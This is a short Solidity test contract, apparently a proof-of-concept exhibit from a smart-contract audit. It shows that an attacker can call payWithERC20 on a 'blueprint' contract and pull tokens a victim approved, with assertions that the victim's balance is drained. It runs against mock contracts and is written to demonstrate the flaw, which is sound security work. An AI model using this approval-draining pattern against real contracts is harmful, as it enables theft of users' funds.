// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_580_L05_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        uint256 beforeBal = mockToken.balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        uint256 afterBal = mockToken.balanceOf(ATTACKER);
        assertEq(afterBal - beforeBal, 100e18, "attacker did not steal victim tokens");
        assertEq(mockToken.balanceOf(VICTIM), 900e18, "victim balance not drained");
    }
}
